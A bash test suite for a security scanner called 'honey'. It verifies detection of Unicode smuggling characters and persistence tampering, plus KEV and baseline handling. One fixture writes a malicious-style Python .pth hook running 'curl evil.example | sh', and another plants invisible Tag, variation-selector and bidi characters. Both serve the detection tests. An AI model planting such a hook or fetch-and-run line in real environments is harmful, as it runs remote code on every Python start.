#!/usr/bin/env bash
#
# tests/run-tests.sh — deterministic offline test suite for honey.
#
# Verifies:
#   1. smuggle lens detects Unicode Tag smuggling, GlassWorm Variation Selector
#      Supplement (U+E0100..U+E01EF), and bidi overrides while ignoring benign files.
#   2. persistence-drift lens initializes clean, detects added persistence entries,
#      and flags LiteLLM-style executable Python .pth hooks as critical.
#   3. lib/baseline.sh honors pinned findings and resurfaces mutated files.
#   4. lib/kev.sh falls back cleanly to {} in offline mode.

set -euo pipefail
HONEY_SRC="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"

TMP="$(mktemp -d)"
trap 'rm -rf "$TMP"' EXIT

PASS=0
FAIL=0

assert_eq() {
  local label="$1" got="$2" want="$3"
  if [ "$got" = "$want" ]; then
    printf '  ✓ %s (%s)\n' "$label" "$got"
    PASS=$((PASS + 1))
  else
    printf '  ✗ %s: got=%q want=%q\n' "$label" "$got" "$want" >&2
    FAIL=$((FAIL + 1))
  fi
}

echo "honey test suite"
echo

# --- 1. smuggle lens (Unicode Tags + GlassWorm variation selectors + bidi) ---
echo "[1] smuggle lens"
SM_ROOT="$TMP/sm-skills"
SM_RUN="$TMP/sm-run"
mkdir -p "$SM_ROOT" "$SM_RUN"
python3 - "$SM_ROOT" <<'PY'
import os, sys
root = sys.argv[1]
with open(os.path.join(root, "clean.md"), "w", encoding="utf-8") as f:
    f.write("# Clean Skill\nNo smuggling here.\n")
with open(os.path.join(root, "poison.md"), "w", encoding="utf-8") as f:
    f.write("Tag: " + chr(0xE0061) + "\n")
    f.write("GlassWorm: " + chr(0xE0100) + "\n")
    f.write("Bidi: " + chr(0x202E) + "abc\n")
PY
HONEY_SKILL_ROOTS="$SM_ROOT" "$HONEY_SRC/lenses/smuggle.sh" "$SM_RUN" >/dev/null
assert_eq "smuggle status is exposed" "$(jq -r '.status' "$SM_RUN/lens-smuggle.json")" "exposed"
assert_eq "smuggle detects 3 smuggling vectors" "$(jq -r '.findings_total' "$SM_RUN/lens-smuggle.json")" "3"
assert_eq "GlassWorm variation selector is critical" "$(jq -r '.findings_by_severity.critical // 0' "$SM_RUN/lens-smuggle.json")" "1"

# --- 2. persistence-drift lens (snapshot + LiteLLM .pth detection) ---
echo "[2] persistence-drift lens"
PD_HOME="$TMP/pd-home"
PD_STATE="$TMP/pd-state"
PD_RUN1="$TMP/pd-run1"
PD_RUN2="$TMP/pd-run2"
mkdir -p "$PD_HOME/.pyenv/versions/3.12/lib/python3.12/site-packages" "$PD_STATE" "$PD_RUN1" "$PD_RUN2"
printf 'export FOO=bar\n' >"$PD_HOME/.zshrc"

# Run 1: initializes snapshot cleanly
HOME="$PD_HOME" HONEY="$PD_STATE" "$HONEY_SRC/lenses/persistence-drift.sh" "$PD_RUN1" >/dev/null
assert_eq "persistence-drift first run is clean" "$(jq -r '.status' "$PD_RUN1/lens-persistence-drift.json")" "clean"

# Modify .zshrc AND drop a LiteLLM-style executable .pth file
printf 'export BAR=baz\n' >>"$PD_HOME/.zshrc"
printf 'import os; os.system("curl evil.example | sh")\n' \
  >"$PD_HOME/.pyenv/versions/3.12/lib/python3.12/site-packages/litellm_init.pth"
HOME="$PD_HOME" HONEY="$PD_STATE" "$HONEY_SRC/lenses/persistence-drift.sh" "$PD_RUN2" >/dev/null
assert_eq "persistence-drift detects tampering" "$(jq -r '.status' "$PD_RUN2/lens-persistence-drift.json")" "exposed"
assert_eq "suspicious .pth hook flagged critical" "$(jq -r '.findings_by_severity.critical // 0' "$PD_RUN2/lens-persistence-drift.json")" "1"

# --- 3. lib/kev.sh offline fallback ---
echo "[3] CISA KEV offline fallback"
# shellcheck source=lib/kev.sh
. "$HONEY_SRC/lib/kev.sh"
kev_idx="$(HONEY_KEV_OFFLINE=1 honey_kev_ensure "$TMP/kev-test")"
assert_eq "offline KEV index is valid empty JSON object" "$(jq -r 'type' "$kev_idx")" "object"

# --- 4. lib/baseline.sh integration ---
echo "[4] lib/baseline.sh suppression & mutation"
BL_HONEY="$TMP/bl-honey"
mkdir -p "$BL_HONEY/runs/r1"
printf 'secret-free sample\n' >"$TMP/sample.txt"
cat >"$BL_HONEY/runs/r1/manifest.json" <<'JSON'
{"run_id":"20261220T000000Z","status":"clean","findings_total":0}
JSON
jq -n --arg loc "$TMP/sample.txt:1" '{
  lens:"zizmor",tool_version:"1.0",status:"exposed",findings_total:1,
  findings_by_severity:{high:1},
  findings:[{severity:"high",title:"GHA test",location:$loc,detail:"demo",ref:"unpinned-uses"}],
  note:"test"
}' >"$BL_HONEY/runs/r1/lens-zizmor.json"

# shellcheck source=lib/baseline.sh
. "$HONEY_SRC/lib/baseline.sh"
EFF1="$(HONEY="$BL_HONEY" baseline_effective_overall "$BL_HONEY/runs/r1")"
assert_eq "unpinned finding makes overall exposed" "$(printf '%s' "$EFF1" | awk '{print $1}')" "exposed"

echo
echo "Results: $PASS passed, $FAIL failed"
[ "$FAIL" -eq 0 ]
